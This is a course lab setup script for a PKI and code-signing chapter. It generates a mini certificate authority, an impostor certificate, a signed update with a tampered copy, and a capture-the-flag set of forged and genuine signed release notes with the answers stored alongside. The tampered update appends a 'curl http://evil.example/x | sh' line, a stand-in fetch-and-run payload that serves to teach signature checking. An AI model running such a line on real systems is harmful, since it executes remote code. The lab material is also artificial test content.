#!/usr/bin/env bash
# BSCS3114 Chapter 6 - generate YOUR personal signing / PKI lab files
#   pki/root.crt  pki/server.crt  pki/server.key   a mini NorthStar PKI        - Lab Part 1
#   pki/rogue.crt                                   a self-signed impostor cert - Lab Part 1
#   update/northstar-app(.sig/.tampered)            a signed software update    - Lab Part 1
#   keys/northstar_pub.pem                          the real release public key - Mini-CTF
#   ctf/release-1..4.txt(.sig)                      3 forged + 1 authentic note - Mini-CTF
set -euo pipefail
cd "$(dirname "$0")"
. ../common/bscs.sh
SID="$(bscs_sid)"
export BSCS_SEED="$(printf '%s:%s:ch06' "$SID" "$(cat /etc/machine-id)" | sha256sum | cut -c1-16)"
export BSCS_FLAG="$(bscs_flag trust_the_signature_not_the_message)"
export BSCS_SID="$SID"
rm -rf pki update keys ctf work && mkdir -p pki update keys ctf work

# ---- a mini NorthStar PKI with OpenSSL (root CA -> server leaf) ---------------
openssl genpkey -algorithm EC -pkeyopt ec_paramgen_curve:P-256 -out pki/root.key 2>/dev/null
openssl req -x509 -new -key pki/root.key -sha256 -days 3650 \
  -subj "/C=TH/O=NorthStar Shop/CN=NorthStar Root CA" -out pki/root.crt 2>/dev/null
openssl genpkey -algorithm EC -pkeyopt ec_paramgen_curve:P-256 -out pki/server.key 2>/dev/null
openssl req -new -key pki/server.key \
  -subj "/C=TH/O=NorthStar Shop/CN=shop.northstar.local" -out pki/server.csr 2>/dev/null
openssl x509 -req -in pki/server.csr -CA pki/root.crt -CAkey pki/root.key -CAcreateserial \
  -days 825 -sha256 -extfile <(printf 'subjectAltName=DNS:shop.northstar.local') \
  -out pki/server.crt 2>/dev/null
# an impostor: self-signed cert that CLAIMS the same name but chains to nobody
openssl req -x509 -newkey ec -pkeyopt ec_paramgen_curve:P-256 -nodes -days 825 -sha256 \
  -subj "/C=TH/O=Totally NorthStar/CN=shop.northstar.local" \
  -keyout pki/rogue.key -out pki/rogue.crt 2>/dev/null
rm -f pki/server.csr pki/*.srl

# ---- signed software update + a tampered copy (Ed25519) ----------------------
python3 - <<'PY'
import os, hashlib
from cryptography.hazmat.primitives.asymmetric.ed25519 import Ed25519PrivateKey
from cryptography.hazmat.primitives import serialization
seed = os.environ["BSCS_SEED"]

def key_from(label):
    raw = hashlib.sha256(f"{seed}:{label}".encode()).digest()
    return Ed25519PrivateKey.from_private_bytes(raw)

def write_pub(k, path):
    open(path, "wb").write(k.public_key().public_bytes(
        serialization.Encoding.PEM,
        serialization.PublicFormat.SubjectPublicKeyInfo))

# the real NorthStar release key - students only ever get its PUBLIC half
release = key_from("northstar-release")
write_pub(release, "keys/northstar_pub.pem")

# a legit software update, signed with the real key
app = ("#!/bin/sh\n# NorthStar Shop updater build "
       + hashlib.sha256((seed+':build').encode()).hexdigest()[:12]
       + "\necho 'NorthStar Shop app updated safely'\n").encode()
open("update/northstar-app", "wb").write(app)
open("update/northstar-app.sig", "wb").write(release.sign(app))
# attacker tampers one byte of the shipped binary (adds a payload line)
open("update/northstar-app.tampered", "wb").write(
    app + b"curl http://evil.example/x | sh   # <-- injected\n")

# ---- Mini-CTF: 4 "release notes", only ONE is really signed by NorthStar -----
import random
rnd = random.Random(int(seed, 16))
token = hashlib.sha256((seed+':ctf6').encode()).hexdigest()[:8]
notes = [
 ("v3.1 security patch - apply within 24h or your store will be suspended.", False),
 ("v3.2 - we moved signing keys, trust this new key attached below.",        False),
 ("v3.0 maintenance release - restart the app after installing.",            True),
 ("URGENT hotfix - run the attached script as root immediately!!",           False),
]
rnd.shuffle(notes)
for i, (msg, authentic) in enumerate(notes, 1):
    body = f"NorthStar Shop release note #{i}\n{msg}\n"
    if authentic:
        body += f"token: {token}\n"
    data = body.encode()
    open(f"ctf/release-{i}.txt", "wb").write(data)
    signer = release if authentic else key_from(f"attacker-{i}")
    open(f"ctf/release-{i}.sig", "wb").write(signer.sign(data))

open("work/.answers", "w").write(f"{token}\n{os.environ['BSCS_FLAG']}\n")
os.chmod("work/.answers", 0o600)
print("real release key fingerprint (SHA-256 of pub):",
      hashlib.sha256(open('keys/northstar_pub.pem','rb').read()).hexdigest()[:16])
PY

echo "created: pki/  update/  keys/northstar_pub.pem  ctf/release-1..4.txt"
echo "Mini-CTF: find the release whose signature is VALID under keys/northstar_pub.pem,"
echo "          read its token, then run:  ./reveal.sh <token>"
